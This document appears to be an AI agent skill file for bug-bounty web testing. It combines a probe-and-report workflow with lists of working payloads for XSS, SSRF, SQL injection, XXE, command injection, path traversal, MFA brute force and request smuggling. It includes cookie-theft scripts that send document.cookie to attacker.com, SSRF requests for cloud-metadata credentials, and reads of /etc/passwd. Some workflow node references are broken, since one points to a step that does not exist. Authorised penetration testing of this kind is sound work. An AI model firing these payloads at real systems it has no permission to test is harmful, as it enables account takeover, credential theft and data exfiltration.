---
name: security-arsenal
description: "Security payloads, bypass tables, wordlists, gf pattern names, always-rejected bug list, and conditionally-valid-with-chain table. Use when you need specific payloads for XSS/SSRF/SQLi/XXE/NoSQLi/command injection/SSTI/IDOR/path-traversal/HTTP smuggling/WebSocket/MFA bypass, or bypass techniques. Submittability and the always-rejected / what-NOT-to-submit decision are owned by triage-validation."
sources: community, public_research
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "target has user-controlled input in web application"
- "application serves HTML/JS content with state-changing actions"
- "presence of authentication/session management"
- "target exposes API endpoints or parameters"
requires:
  - "network connectivity to target"
  - "valid authentication credentials or session token"
  - "ability to intercept/modify requests or user agent"
skip_if:
  - "target is read-only informational site with no state-changing functionality"
  - "application is API-only with JSON responses only"
  - "no user-controlled input points identified"
related_skills:
  hunt-xss: "When XSS is detected, use this skill for payload confirmation and impact demonstration"
  hunt-ssrf: "When SSRF is detected, use this skill for internal service targeting payloads"
  hunt-sqli: "When SQLi is detected, use this skill for injection syntax and bypass techniques"
  hunt-csrf: "CSRF bypasses often complement auth bypass techniques in this arsenal"
  triage-validation: "Validates submittability of findings from this skill"

## GRAPH

### 1. DETECT_INPUT_VECTOR
type: probe
action: "Identify user-controlled input points in target application"
run: |
  gf xss $TARGET | grep -E "(search|comment|name|email|input)"
  gf ssrf $TARGET | grep -E "(url|endpoint|redirect)"
  gf sqli $TARGET | grep -E "(query|id|param)"
  gf idor $TARGET | grep -E "(user|account|profile)"
pass: "At least one input vector found" → 2. CLASSIFY_INPUT_TYPE
fail: "No input vectors found" → 5. SKIP
note: "Use gf patterns from this skill's GF section for comprehensive discovery"

### 2. CLASSIFY_INPUT_TYPE
type: detect
action: "Determine input context (HTML attribute, URL parameter, JSON body, etc.)"
run: |
  # Check if input is reflected in page response
  curl -s "$TARGET/$ENDPOINT" | grep "$MARKER"
  # Check if input goes to backend
  curl -s -X POST "$TARGET/api/endpoint" -d "test=$MARKER"
pass: "Input reflected in HTML context" → 3. TEST_XSS
fail: "Input processed server-side" → 4. MAP_TO_INJECTION_TYPE
note: "Marker discipline: use unique random string to confirm reflection"

### 3. TEST_XSS
type: probe
action: "Test for XSS using payloads from this skill"
run: |
  # Basic XSS probes
  echo "<script>alert('$MARKER')</script>" | curl -s -X POST "$TARGET/search" -d "q=$(base64 -w0 -)"
  # Try CSP bypass techniques if blocked
  echo "<img src=x onerror=fetch('https://attacker.com?$MARKER')>" | curl -s -X POST "$TARGET/comment" -d "content=$(base64 -w0 -)"
pass: "Payload executes in browser, confirms XSS" → 4. DOCUMENT_IMPACT
fail: "No execution observed" → 5. NOT_VULNERABLE
note: "Always use OOB confirmation for blind XSS"

### 4. DOCUMENT_IMPACT
type: report
severity: Medium
action: "Capture evidence and determine real impact"
run: |
  # Capture screenshot of XSS execution
  # Record data exfil if cookie theft successful
  # Document affected user roles/accounts
pass: "Evidence captured, impact assessed" → 6. WRITE_FINDING
fail: "Cannot capture evidence" → 5. NOT_VULNERABLE
note: "Severity increases with data theft, account takeover, or financial impact"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Input vector not exploitable, move to next target"
run: |
  # Log and continue scanning
  echo "$(date): $ENDPOINT not vulnerable" >> scan.log
pass: "Always" → END
fail: "Always" → END
note: "False positives prevented by validation gate"

### 6. WRITE_FINDING
type: report
severity: High
action: "Submit validated finding with full chain proof"
run: |
  # Compile full report with payloads, evidence, and impact chain
  # Include OOB confirmation
  # Submit through triage-validation workflow
pass: "Finding submitted successfully" → END
fail: "Submission rejected" → 2. REVISE_FINDING
note: "Follow 7-question triage validation before submission"

## PAYLOADS

### XSS PAYLOADS
```javascript
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
javascript:alert(document.domain)
```

### COOKIE THEFT PROOFS
```javascript
<script>document.location='https://attacker.com/c?c='+document.cookie</script>
<img src=x onerror="fetch('https://attacker.com?c='+document.cookie)">
<script>fetch('https://attacker.com?c='+btoa(document.cookie))</script>
```

### CSP BYPASS TECHNIQUES
```javascript
<img src=x onerror="fetch('https://attacker.com?d='+btoa(document.cookie))">
<script nonce="NONCE_FROM_PAGE">alert(1)</script>
{{constructor.constructor('alert(1)')()}}
```

### SSRF PAYLOADS
```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://localhost:6379
http://[::1]
http://2130706433
```

### SQL INJECTION PAYLOADS
```sql
' OR '1'='1
' UNION SELECT NULL--
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)%%
/*!50000 SELECT*/ * FROM users
```

### XXE PAYLOADS
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.burpcollaborator.net/xxe">]>
```

### COMMAND INJECTION PAYLOADS
```bash
; id
$(sleep 5)
`ping -c 1 attacker.com`
${IFS}cat /etc/passwd
```

### PATH TRAVERSAL PAYLOADS
```bash
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
/etc/passwd%00.jpg
```

### IDOR PAYLOADS
```bash
GET /api/user/123/profile → GET /api/user/124/profile
GET /api/profile/a1b2c3d4-... → GET /api/profile/e5f6g7h8-...
```

### MFA BYPASS PAYLOADS
```bash
ffuf -u "https://target.com/api/verify-otp" -d '{"otp":"FUZZ"}' -w <(seq -w 000000 999999)
```

### HTTP SMUGGLING PAYLOADS
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0
```

### WEBSOCKET PAYLOADS
```javascript
{"action": "admin.getToken", "userId": "1"}
```

### SAML ATTACKS
```xml
<NameID>admin<!---->@company.com</NameID>
```

## VALIDATION

Before reporting ANY finding, confirm ALL three:
1. The payload actually executes in target environment (OOB confirmation or browser verification)
2. The payload leads to real impact (data access, account takeover, RCE, etc.)
3. Evidence is captured (screenshot, curl output, Collaborator callback, or server log)

False positives:
- Payloads that only work in isolated browser but not target environment
- Non-state-changing XSS on public read-only pages
- OOB callbacks without actual data exfil or privilege escalation

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| XSS on admin panel | hunt-ato | Account takeover via session theft |
| SSRF to internal service | hunt-ssrf | Database access or service compromise |
| SQLi with UNION SELECT | hunt-sqli | Data exfiltration |
| IDOR to admin account | hunt-privilege-escalation | Vertical privilege escalation |
| Clickjacking on auth form | hunt-csrf | Bypass CSRF protections |
| JWT none algorithm | hunt-jwt | Authentication bypass |

## REFERENCES

- gf patterns: xss, ssrf, sqli, idor, redirect, lfi, rce, ssti, debug_logic, secrets
- Burp Collaborator for OOB validation
- interactsh-client for alternative OOB
- hunt-xss, hunt-ssrf, hunt-sqli, hunt-csrf skills for chained workflows
- triage-validation for final submission gate